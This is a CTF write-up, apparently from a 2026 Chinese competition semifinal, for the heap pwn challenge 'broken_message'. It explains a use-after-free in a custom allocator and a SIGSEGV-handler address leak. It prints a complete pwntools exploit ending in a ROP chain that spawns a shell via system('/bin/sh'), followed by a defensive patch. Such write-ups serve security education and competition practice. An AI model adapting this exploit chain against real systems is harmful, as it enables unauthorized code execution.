---
赛事: 第三届「长城杯」网数智安全大赛（防护赛）半决赛
年份: 2026
阶段: 半决赛
题目: broken_message
方向: Pwn（堆 UAF · freelist 指针保护 · SIGSEGV handler · 备用栈 · ret2system）
来源:
  - 先知社区 hellor《2026 CISCN&长城杯半决赛 AWDP-PWN》2026-04-02
  - https://xz.aliyun.com/news/91900
  - https://github.com/CTF-Archives/2025-CCB-CISCN-Semis（附件 broken_manager.zip）
抓取时间: 2026-12-13
完整度: 完整（含结构体逆向、完整 exp 与补丁指令）
---

# broken_message

- 方向：Pwn（AWDP 攻击题）
- 附件：`broken_manager.zip`（`pwn` 二进制 + `libc.so.6`）
- 作者附的本题及本场全部 Pwn 附件网盘：<https://pan.quark.cn/s/ed26974c74d5>
- 作者原 exp 里 `file_name = './pwn'`、远程 `remote('10.11.253.70', 24723)`

## 题目机制：自研 arena 管理器

逆向出的结构体：

```c
struct broken_arena // sizeof=0x40
00000000 {
00000000     unsigned __int64 magic;               // XREF: .bss:g_root_arena/r
00000008     unsigned __int64 freelist_decode_mask; // XREF: arena_alloc+12D/r
00000010     unsigned int freelist_cookie;        // XREF: arena_alloc+137/r / arena_alloc+213/r
00000014     unsigned int bytes_left;
00000018     unsigned int arena_size;
0000001C     unsigned int _pad;
00000020     struct broken_arena *next;            // XREF: arena_init+A5/w
00000028     struct broken_arena *prev;            // XREF: arena_init+73/r / +82/r ...
00000030     void *bump_cursor;
00000038     unsigned int *freelist_heads;         // XREF: arena_alloc:loc_15F1/r / arena_alloc+118/r ...
00000040 };
```

关键点：`arena_init` 里**在堆上注册了一块备用栈**（`bump_cursor` 指向的区域）。这个设计成了后面泄地址的枢纽。

## 漏洞点

**UAF**：free 之后对象仍在表里可被 `show` / `edit` 访问。

难点在于 **free 链表的指针带保护**——存进去的是 `heap_addr ^ key`（`freelist_decode_mask` / `freelist_cookie` 参与），形式类似高版本 glibc 的 safe-linking。所以：

- 直接 `show` 一个已 free 的块，读到的是 `heap ^ key`，不是 heap；
- **无法直接泄露 heap 地址**。

## 突破口：程序自己注册了 SIGSEGV handler

崩溃时程序**把出错的地址打印出来**，且在**备用栈上重新启动一个 `main`**（不退出进程）。这个"友好"行为把 key 送了出来：

1. `free(0)` 两次（double free）→ `show(0)` 得到 `key_a = heap ^ key`（只读低 4 字节）；
2. `add(1, 0x100, 0x80808080)`：往已 free 的块里写 `0x80808080`，把它当指针链入 bin；
3. 再 `add` 两次触发解链，程序把非法地址打印出来 —— 这个地址正是 `0x80808080 ^ key`；
4. 于是 `key = leaked ^ 0x80808080`，进而 `heap = key ^ key_a`（作者的算法见 exp，末尾还要 `- 4` 修正）。

关键洞察：**备用栈就在 heap 上**，所以知道 heap 就等价于知道栈地址。之后读备用栈上的返回地址即可泄 libc，最后 `ret2system`。

## 完整 exp（作者原文）

```python
#!/usr/bin/python3
from pwn import *

context(log_level="debug", os="linux", arch="amd64")

pr = lambda x: success('\x1b[01;38;5;214m' + hex(x) + '\x1b[0m')
sl = lambda x: p.sendline(x)
s  = lambda x: p.send(x)
rt = lambda x: p.recvuntil(x)
ru = lambda x: u64(p.recv(x).ljust(8, b'\x00'))
ri = lambda x: int(p.recv(x), 16)
it = lambda: p.interactive()

file_name = './pwn'
p = process(file_name)
# p = remote('10.11.253.70', 24723)
elf_file  = ELF(file_name)
libc_file = ELF("./libc.so.6")

context.log_level = 'debug'
context(arch=elf_file.arch, bits=elf_file.bits, endian=elf_file.endian, os=elf_file.os)


def add(idx, size, content):
    rt(">>")
    sl('1')
    rt(": ")
    sl(str(idx))
    rt(": ")
    sl(str(size))
    rt(": ")
    s(content)


def free(idx):
    rt(">>")
    sl('2')
    rt(": ")
    sl(str(idx))


def show(idx):
    rt(">>")
    sl('3')
    rt(": ")
    sl(str(idx))


def edit(idx, content):
    rt(">>")
    sl('4')
    rt(": ")
    sl(str(idx))
    rt(": ")
    s(content)


# ---- 第一轮：double free 拿 heap^key ----
add(0, 0x100, b'\x80' * 4)
free(0)
free(0)
show(0)
key_a = ru(4)
pr(key_a)

# 写 0x80808080 把伪造地址链入 bin
add(1, 0x100, b'\x80\x80\x80\x80')
add(2, 0x100, b'\x80\x80\x80\x80')
add(3, 0x100, b'')

# SIGSEGV handler 打印 0x80808080 ^ key
rt('0x')
key_1        = ri(12) ^ 0x80808080
heap_address_1 = (key_1 ^ key_a) - 4
pr(heap_address_1)

# ---- 第二轮：已知 heap，反算 key，得到任意地址读写 ----
add(0, 0x100, b'\x80' * 4)
free(0)
free(0)
show(0)
key_b = ru(4)

heap_address_2 = heap_address_1 + 0x4000 + 4          # 备用栈所在的下一段 heap
srop_address   = heap_address_1 - 0xc28 + 0x640       # 备用栈上返回地址的位置
key_2          = heap_address_2 ^ key_b
pr(srop_address)

add(1, 0x100, p64(srop_address ^ key_2)[0:4])
add(2, 0x100, b'0')
add(3, 0x100, b'0')
show(3)

# ---- 泄 libc ----
libc_base_address = u64(p.recv(6) + b'\x00\x00') - 0x45330
pr(libc_base_address)

ret_gadget      = libc_file.search(asm("ret"), executable=True).__next__() + libc_base_address
pop_rdi_gadget  = libc_file.search(asm("pop rdi; ret"), executable=True).__next__() + libc_base_address
bin_sh_address  = libc_file.search('/bin/sh').__next__() + libc_base_address
system_address  = libc_file.sym['system'] + libc_base_address

edit(3, p64(pop_rdi_gadget) + p64(bin_sh_address) + p64(ret_gadget) + p64(system_address))

rt('>>')
sl('5')       # 触发 return，走备用栈退出
it()
```

## 防御（AWDP 防守分）

作者的判断：**把"清 size"改成"清 heap 指针"**。

```asm
; 原（只把 size 字段清 0，指针仍在，故 UAF 成立）
lea     rdx, ds:0[rax*4]
lea     rax, dword_5140
mov     dword ptr [rdx+rax], 0

; 改（按 8 字节索引清掉 heap 指针）
lea     rdx, ds:0[rax*8]
lea     rax, qword_50C0
mov     qword ptr [rdx+rax], 0
nop
```

两处的差别是索引倍率 `*4 → *8`、基址 `dword_5140 → qword_50C0`、写入宽度 `dword → qword`，长度靠 `nop` 对齐。语义上等于：

```c
free(chunks[idx]);
chunks[idx].size = 0;
chunks[idx].ptr  = NULL;   // ← 补上这一句，双 free / show 全部失效
```

## 要点

- 自研分配器 + 指针保护，看似把泄露口堵死；**程序自己注册的 SIGSEGV handler 反倒成了 oracle**——崩溃地址 = 伪造值 ^ key。
- 备用栈放在 heap 上，一个 heap 地址同时打通"任意写"和"栈地址已知"两件事。
- 两轮利用是必需的：第一轮只为求 key/heap（要靠崩溃打印），第二轮才拿到任意读写。
- 泄 libc 的偏移 `0x45330` 取决于备用栈上那个返回地址落在哪个 libc 函数里，换 libc 版本要重算。

## 参考

- 先知社区 hellor《2026 CISCN&长城杯半决赛 AWDP-PWN》<https://xz.aliyun.com/news/91900>
- 附件网盘 <https://pan.quark.cn/s/ed26974c74d5>
- 原仓库 <https://github.com/CTF-Archives/2025-CCB-CISCN-Semis>
